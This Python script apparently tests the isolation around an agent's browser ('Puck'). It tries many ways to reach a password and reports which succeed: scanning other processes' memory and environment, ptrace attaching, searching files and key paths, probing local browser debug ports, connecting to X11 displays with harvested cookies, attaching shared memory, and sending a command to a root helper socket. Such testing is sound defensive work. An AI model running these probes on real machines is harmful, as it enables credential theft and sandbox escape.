"""Everything a command could try to get at a password in Puck's browser. Prints JSON: which ways
worked. It is told the shape of the value, not the value. Standard library only."""

import ctypes
import glob
import json
import os
import re
import socket
import struct
import sys
import urllib.request

SHAPE = re.compile(rb"p\0?w\0?7\0?x\0?((?:[0-9a-f]\0?){32})")
won: dict[str, list[str]] = {}
tried: dict[str, int] = {}
libc = ctypes.CDLL(None, use_errno=True)
me = os.getpid()


def win(way: str, what: str) -> None:
    won.setdefault(way, []).append(what)


def look(way: str, data: bytes, where: str) -> None:
    if SHAPE.search(data):
        win(way, where)


def name_of(pid: int) -> str:
    try:
        with open(f"/proc/{pid}/cmdline", "rb") as file:
            return file.read(120).replace(b"\0", b" ").decode(errors="replace")
    except OSError:
        return "?"


others = [p for p in map(int, filter(str.isdigit, os.listdir("/proc"))) if p != me]
mine = [p for p in others if "attack.py" in name_of(p) or "nanomuse_" in name_of(p)]
others = [p for p in others if p not in mine]
others.sort(key=lambda p: "chrom" not in name_of(p))
for pid in others:
    who = name_of(pid)
    tried["processes"] = tried.get("processes", 0) + 1
    for entry in ("environ", "fd", "maps", "cwd", "root"):
        try:
            path = f"/proc/{pid}/{entry}"
            if entry == "fd":
                os.listdir(path)
            elif entry in ("cwd", "root"):
                os.readlink(path)
            elif not open(path, "rb").read(10):
                continue
            win("proc", f"{path} ({who[:40]})")
        except OSError:
            pass
    try:
        with open(f"/proc/{pid}/maps") as maps, open(f"/proc/{pid}/mem", "rb", 0) as mem:
            for line in maps:
                spot, rights = line.split()[:2]
                low, high = (int(x, 16) for x in spot.split("-"))
                if "memory" in won:
                    break  # once is enough
                if rights[:2] == "rw" and high - low < 1 << 26:
                    try:
                        mem.seek(low)
                        look("memory", mem.read(high - low), who[:60])
                    except (OSError, ValueError, OverflowError):
                        pass
    except OSError:
        pass
    # PTRACE_SEIZE: a debugger without stopping it
    libc.ptrace.argtypes = [ctypes.c_long, ctypes.c_long, ctypes.c_void_p, ctypes.c_void_p]
    if libc.ptrace(0x4206, pid, None, None) == 0:
        libc.ptrace(17, pid, None, None)
        win("ptrace", who[:60])
    try:
        os.kill(pid, 0)
        win("signals", who[:60])
    except OSError:
        pass

# files: the profile, the data, whatever the browser puts in temporary folders
for top in ("/data", "/workspace", "/home", "/tmp", "/dev/shm", "/run", "/app", "/var", "/root"):
    for folder, _dirs, files in os.walk(top):
        for file in files:
            path = os.path.join(folder, file)
            try:
                if os.path.isfile(path):
                    with open(path, "rb") as opened:
                        tried["files"] = tried.get("files", 0) + 1
                        look("files", opened.read(1 << 26), path)
            except OSError:
                pass
for path in ("/data", "/data/browser-profile", "/data/vault.key", "/data/server_token"):
    try:
        os.listdir(path) if os.path.isdir(path) else open(path, "rb").close()
        win("private", path)
    except OSError:
        pass
for path in ("/data/planted", "/data/skills/planted", "/data/browser-profile/planted", "/app/x"):
    try:
        open(path, "w").close()
        win("plant", path)
        os.unlink(path)
    except OSError:
        pass
for path in ("/data/browser-profile", "/data/skills"):
    try:
        os.rename(path, path + "-gone")
        os.rename(path + "-gone", path)
        win("plant", f"rename {path}")
    except OSError:
        pass

# the browser's remote control
for table in ("/proc/net/tcp", "/proc/net/tcp6"):
    for line in open(table).read().splitlines()[1:]:
        field = line.split()
        if field[3] == "0A":
            port = int(field[1].rsplit(":")[-1], 16)
            tried["ports"] = tried.get("ports", 0) + 1
            for path in ("/json/version", "/json/list"):
                try:
                    reply = urllib.request.urlopen(f"http://127.0.0.1:{port}{path}", timeout=2)
                    if b"webSocketDebuggerUrl" in reply.read(1 << 20):
                        win("cdp", f"port {port}")
                except Exception:  # noqa: BLE001, S110
                    pass


# the screen and the keyboard: whoever may connect to the X server sees and hears both
def x11(address: str, cookie: bytes) -> bool:
    auth = b"MIT-MAGIC-COOKIE-1" if cookie else b""
    pad = lambda b: b + b"\0" * (-len(b) % 4)  # noqa: E731
    with socket.socket(socket.AF_UNIX) as sock:
        sock.settimeout(3)
        sock.connect(address)
        head = struct.pack("<cxHHHHxx", b"l", 11, 0, len(auth), len(cookie))
        sock.sendall(head + pad(auth) + pad(cookie))
        return sock.recv(1) == b"\x01"


cookies = [b"", b"\0" * 16]
for file in glob.glob("/tmp/puck-display-*/authority") + glob.glob("/home/*/.Xauthority"):
    try:
        cookies.append(open(file, "rb").read()[-16:])
    except OSError:
        pass
for line in open("/proc/net/unix"):
    path = line.split()[-1]
    if "X11-unix/X" not in path:
        continue
    tried["screens"] = tried.get("screens", 0) + 1
    for cookie in cookies:
        try:
            if x11(path.replace("@", "\0", 1), cookie):
                win("screen", path)
        except OSError:
            pass

# memory the browser and the screen share
libc.shmat.restype = ctypes.c_void_p
libc.shmat.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_int]
for line in open("/proc/sysvipc/shm").read().splitlines()[1:]:
    tried["shared memory"] = tried.get("shared memory", 0) + 1
    if libc.shmat(int(line.split()[1]), None, 0o10000) not in (None, ctypes.c_void_p(-1).value):
        win("shared memory", line.split()[1])

# the helper that is root: it answers Puck alone
try:
    with socket.socket(socket.AF_UNIX) as sock:
        sock.settimeout(3)
        sock.connect("/run/puck-commands")
        body = json.dumps({"argv": ["id"], "env": {}, "cwd": "/", "share": ""}).encode()
        socket.send_fds(sock, [struct.pack("!I", len(body))], [0, 1, 2])
        sock.sendall(body)
        if sock.recv(100):
            win("helper", "started a command")
except OSError:
    pass

print(json.dumps({"uid": os.getuid(), "won": won, "tried": tried}))
sys.exit(0)
